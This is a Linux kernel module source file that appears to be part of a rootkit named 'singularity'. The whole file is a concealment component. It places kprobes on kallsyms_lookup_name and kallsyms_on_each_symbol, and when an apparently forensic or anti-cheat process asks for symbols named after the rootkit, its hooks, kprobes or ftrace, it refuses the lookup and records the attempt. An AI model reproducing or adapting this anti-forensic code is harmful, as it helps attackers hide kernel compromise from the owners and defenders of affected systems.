// SPDX-License-Identifier: GPL-2.0
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include "singularity_core.h"

static int kallsyms_lookup_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char __user *name_user = (const char __user *)PT_REGS_ARG0(regs);
	char name[256];

	if (sg_forensic_is_ac_pid(current->tgid)) {
		if (name_user && strncpy_from_user(name, name_user, sizeof(name)) > 0) {
			if (strstr(name, "singularity") ||
			    strstr(name, "hook") ||
			    strstr(name, "sg_") ||
			    strstr(name, "sg_") ||
			    strstr(name, "kprobe") ||
			    strstr(name, "ftrace")) {
				sg_forensic_log(current->pid, "kallsyms_lookup", "blocked_symbol", 0);
				return 1;
			}
		}
	}
	return 0;
}

static int kallsyms_on_each_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid)) {
		sg_forensic_log(current->pid, "kallsyms_on_each", "probed", 0);
	}
	return 0;
}

static struct kprobe kallsyms_lookup_kp = {
	.symbol_name = "kallsyms_lookup_name",
	.pre_handler = kallsyms_lookup_pre_handler,
};

static struct kprobe kallsyms_on_each_kp = {
	.symbol_name = "kallsyms_on_each_symbol",
	.pre_handler = kallsyms_on_each_pre_handler,
};

int l3_kallsyms_init(void)
{
	if (g_syms.sys_call_table) {
		sg_install_hook("l3_kallsyms_lookup", SG_HOOK_KPROBE,
				"kallsyms_lookup_name", kallsyms_lookup_pre_handler, NULL);
		sg_install_hook("l3_kallsyms_on_each", SG_HOOK_KPROBE,
				"kallsyms_on_each_symbol", kallsyms_on_each_pre_handler, NULL);
	}
	return 0;
}

void l3_kallsyms_exit(void)
{
	sg_uninstall_hook("l3_kallsyms_on_each");
	sg_uninstall_hook("l3_kallsyms_lookup");
}